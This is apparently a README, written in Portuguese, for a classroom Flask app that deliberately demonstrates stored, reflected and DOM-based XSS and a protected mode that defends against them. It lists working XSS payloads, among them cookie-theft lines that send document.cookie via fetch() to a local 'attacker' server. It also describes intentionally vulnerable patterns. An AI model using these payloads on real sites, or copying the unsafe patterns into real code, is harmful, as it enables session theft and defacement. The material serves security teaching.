# Demonstração de XSS (Cross-Site Scripting) com Flask

Aplicação web simples, desenvolvida em Python com Flask, criada para **demonstrar na prática um ataque de XSS** e mostrar como ele pode ser mitigado. A aplicação possui dois modos de funcionamento:

- **Modo vulnerável (padrão):** nenhuma proteção ativa. Os ataques de XSS funcionam.
- **Modo protegido:** pode ser ativado com um clique. A aplicação passa a enviar o cabeçalho `Content-Security-Policy` e a marcar o cookie de sessão como `HttpOnly`, o que bloqueia os ataques demonstrados.

O projeto foi feito para a apresentação da disciplina de Segurança da Informação (IFPE) e roda **somente na máquina local**.

---

## Aviso

Esta aplicação é **propositalmente vulnerável** e tem finalidade exclusivamente educacional. Não a publique em servidores públicos e não use as técnicas aqui descritas contra sistemas sem autorização. Todos os testes devem ser feitos apenas em `127.0.0.1`.

---

## Sumário

1. [O que é XSS](#o-que-é-xss)
2. [Estrutura do projeto](#estrutura-do-projeto)
3. [Como executar](#como-executar)
4. [Páginas da aplicação](#páginas-da-aplicação)
5. [Modo vulnerável e modo protegido](#modo-vulnerável-e-modo-protegido)
6. [Servidor do atacante](#servidor-do-atacante)
7. [Comandos XSS para teste](#comandos-xss-para-teste)
8. [Como se defender na prática](#como-se-defender-na-prática)

---

## O que é XSS

Cross-Site Scripting (XSS) é uma falha em que uma aplicação web inclui, na página enviada ao navegador, conteúdo fornecido pelo usuário **sem tratá-lo adequadamente**. Com isso, o navegador da vítima interpreta esse conteúdo como código e o executa, no contexto do site legítimo.

Consequências comuns: roubo de cookies de sessão, alteração visual da página, redirecionamento para sites falsos e execução de ações em nome da vítima.

Esta demonstração cobre os três tipos principais:

| Tipo | Como funciona | Onde é demonstrado |
|---|---|---|
| **Armazenado (Stored)** | O código malicioso é salvo no servidor e executado para todo usuário que abrir a página. | Página de comentários |
| **Refletido (Reflected)** | O código vem na URL e é devolvido imediatamente na resposta. A vítima precisa abrir o link. | Página de busca |
| **Baseado em DOM (DOM-based)** | O código é injetado no navegador por scripts da própria página, a partir de dados como o fragmento da URL (`#`). O servidor nem chega a ver o payload. | Página de saudação |

---

## Estrutura do projeto

```
.
├── app.py               # Aplicação principal (vítima) - porta 5000
├── atacante.py          # Servidor do atacante, recebe cookies roubados - porta 6001
├── comandos-xss.txt     # Lista de payloads usados nos testes
├── templates/           # Páginas HTML da aplicação
│   ├── base.html        # Cabeçalho, navegação e rodapé, compartilhados por todas as páginas
│   ├── inicio.html
│   ├── login.html
│   ├── comentarios.html
│   ├── busca.html
│   └── saudacao.html
└── static/
    ├── estilo.css        # Estilo único do site
    ├── saudacao.js       # Lógica da página de saudação (XSS baseado em DOM)
    └── atualizar.js      # Atualização automática das páginas abertas (ver abaixo)
```

---

## Como executar

### Requisitos

- Python 3.8 ou superior
- Flask

### Instalação

```bash
pip install flask
```

### Execução

São necessários **dois terminais**, pois a demonstração usa dois servidores.

**Terminal 1 - aplicação alvo:**

```bash
python app.py
```

Acesse em: http://127.0.0.1:5000

**Terminal 2 - servidor do atacante:**

```bash
python atacante.py
```

Ele fica escutando em `http://127.0.0.1:6001` e mostra no terminal tudo o que receber.

---

## Páginas da aplicação

| Rota | Método | Função |
|---|---|---|
| `/` | GET | Página inicial. Mostra a sessão atual e o botão para alternar o modo. |
| `/login` | GET, POST | Simula um login. Informando um nome de usuário, cria o cookie `id_sessao` (no formato `sessao-de-<usuario>-12345`). |
| `/comentarios` | GET, POST | Mural de comentários. Os comentários ficam salvos em memória e são exibidos a todos. Alvo do **XSS armazenado**. |
| `/busca?termo=...` | GET | Exibe o termo pesquisado. Alvo do **XSS refletido**. |
| `/saudacao` | GET | Página que processa dados no navegador. Alvo do **XSS baseado em DOM**. |
| `/alternar-modo` | POST | Alterna entre modo vulnerável e modo protegido, e volta para a página em que o usuário estava. |

Observações:

- Os comentários ficam em uma lista na memória. **Ao reiniciar o servidor, todos são apagados.**
- O modo (vulnerável ou protegido) é global: vale para todos que acessam a aplicação.
- **Atualização automática:** o arquivo `static/atualizar.js`, carregado em todas as páginas através do `/estado`, consulta o servidor a cada 1,5 segundo. Se o modo mudar ou um novo comentário for postado em qualquer navegador, as páginas abertas recarregam sozinhas, sem precisar de F5. O login, por ser um cookie, continua valendo só no navegador em que foi feito.

---

## Modo vulnerável e modo protegido

O modo é alternado pelo botão disponível nas páginas, que envia uma requisição `POST` para `/alternar-modo`. O estado fica guardado na variável `modo_seguro`.

### Modo vulnerável (padrão)

- Nenhum cabeçalho de segurança é enviado.
- O cookie `id_sessao` é criado **sem** a flag `HttpOnly`, portanto pode ser lido por JavaScript através de `document.cookie`.
- Scripts inline, manipuladores de evento (`onerror`, `onload`) e requisições para outros endereços são permitidos.

### Modo protegido

Três defesas passam a valer, e cada uma barra uma parte diferente do ataque:

1. **Escape de saída.** Nos templates, `{{ comentario }}` e `{{ termo }}` passam a ser usados sem o filtro `| safe`, e o Jinja2 escapa automaticamente `<`, `>`, `"` e `'`. O payload chega ao navegador como texto comum, não como HTML, e por isso **não chega a executar**. Na página de saudação, o `saudacao.js` troca `innerHTML` por `textContent`, que tem o mesmo efeito. **É essa defesa que neutraliza os ataques desta demonstração.**

2. **Cookie `HttpOnly`**, definido no login com `httponly=modo_seguro`. Com essa flag, o JavaScript não consegue ler o cookie, então `document.cookie` não o revela. Essa proteção é independente da anterior: mesmo que um script rodasse, ele não conseguiria ler o cookie.

3. **Content Security Policy (CSP)**, adicionada a todas as respostas pela função `aplicar_csp`:

   ```
   Content-Security-Policy: default-src 'self'; script-src 'self'
   ```

   Essa política impediria scripts inline e requisições para fora do servidor, mas **nos testes desta demonstração ela não chega a ser acionada**: como o payload já é escapado antes de chegar ao navegador, nenhum script inline é gerado para a CSP bloquear. Ela é incluída como uma camada extra, do tipo que uma aplicação real deveria ter, mesmo que aqui o escape já resolva o problema sozinho. Por isso, ao abrir o console do navegador (F12) no modo protegido, não aparecem erros de CSP.

### Atenção ao testar o cookie HttpOnly

O cookie é criado **no momento do login**. Se você fez login no modo vulnerável e depois ativou o modo protegido, o cookie antigo continua sem `HttpOnly`. Para demonstrar corretamente essa defesa, **ative o modo protegido e faça login novamente**.

---

## Servidor do atacante

O arquivo `atacante.py` simula o servidor controlado por quem realiza o ataque. Ele expõe uma única rota:

```
GET http://127.0.0.1:6001/roubar?cookie=<valor>
```

Ela recebe o valor do parâmetro `cookie` e o imprime no terminal:

```
[ATACANTE] Cookie roubado: id_sessao=sessao-de-fulano-12345
```

Quando um payload de roubo de cookie é executado na página da vítima, o navegador envia o cookie para esse endereço, e o resultado aparece no terminal do atacante.

---

## Comandos XSS para teste

Todos os payloads estão em `comandos-xss.txt`. Abaixo estão organizados por finalidade.

### 1. Efeitos visuais (sem popup)

Usados no campo de comentário ou na busca. Alteram a aparência da página para evidenciar que o código foi executado.

```html
<script>document.body.style.background='red'</script>
<script>document.body.style.background='lime'</script>
<script>document.title='Página comprometida'</script>
<script>document.body.innerHTML='<h1 style="color:red">Hackeado por Breno</h1>'</script>
<script>document.body.style.transform='rotate(180deg)'</script>
```

### 2. Com popup (alert)

Útil caso o navegador não esteja bloqueando janelas de alerta.

```html
<script>alert('XSS armazenado')</script>
<script>alert(document.cookie)</script>
<script>alert('Site vulnerável: ' + document.domain)</script>
```

O segundo exemplo mostra o cookie de sessão na tela. O terceiro mostra o domínio em que o script está rodando.

### 3. Variações de sintaxe

Mostram que bloquear apenas a palavra `<script>` não resolve o problema, pois existem várias outras formas de executar JavaScript.

```html
<img src=x onerror="document.title='XSS via img'">
<svg onload="document.body.style.background='orange'">
<body onload="alert('XSS via body')">
<iframe src="javascript:alert('XSS via iframe')"></iframe>
```

### 4. Roubo de cookie

Enviam o cookie da vítima para o servidor do atacante. Requerem que o `atacante.py` esteja em execução.

```html
<script>fetch('http://127.0.0.1:6001/roubar?cookie=' + document.cookie)</script>
<img src=x onerror="fetch('http://127.0.0.1:6001/roubar?cookie=' + document.cookie)">
<svg onload="fetch('http://127.0.0.1:6001/roubar?cookie=' + document.cookie)">
```

Para o cookie existir, é preciso ter feito login antes na aplicação.

### 5. XSS refletido

O payload vai na URL, no parâmetro `termo` da página de busca. Basta abrir o link.

```
http://127.0.0.1:5000/busca?termo=<script>document.title='XSS+refletido'</script>
http://127.0.0.1:5000/busca?termo=<script>document.body.style.background='lime'</script>
http://127.0.0.1:5000/busca?termo=<img src=x onerror="document.title='via_img'">
```

### 6. XSS baseado em DOM

O payload vai no fragmento da URL (depois do `#`), que é lido pelo JavaScript da página de saudação.

```
http://127.0.0.1:5000/saudacao#<svg onload=document.body.style.background='red'>
http://127.0.0.1:5000/saudacao#<svg onload=document.title='XSS+DOM+funcionou'>
http://127.0.0.1:5000/saudacao#<img src=x onerror="document.body.innerHTML='Invadido via DOM'">
```

Nesse tipo de ataque, `<script>` normalmente não funciona quando inserido via `innerHTML`, por isso são usados `<svg onload>` e `<img onerror>`.

---

## Como se defender na prática

As proteções deste projeto são apenas uma parte do conjunto de boas práticas. Em uma aplicação real, o ideal é combinar:

- **Escape de saída (output encoding):** transformar caracteres como `<`, `>`, `"` e `'` em entidades HTML antes de exibir qualquer dado do usuário. O Jinja2 já faz isso por padrão, desde que não se use o filtro `|safe` nem a opção `autoescape` desativada.
- **Validação de entrada:** aceitar apenas o formato esperado para cada campo.
- **Content Security Policy:** restringir de onde scripts podem ser carregados e executados, evitando scripts inline.
- **Cookies com `HttpOnly`, `Secure` e `SameSite`:** reduzem o impacto do roubo de sessão.
- **Evitar APIs perigosas no front-end:** preferir `textContent` a `innerHTML` ao inserir dados do usuário na página.
- **Bibliotecas de sanitização:** quando for necessário aceitar HTML do usuário, usar ferramentas dedicadas, como DOMPurify.
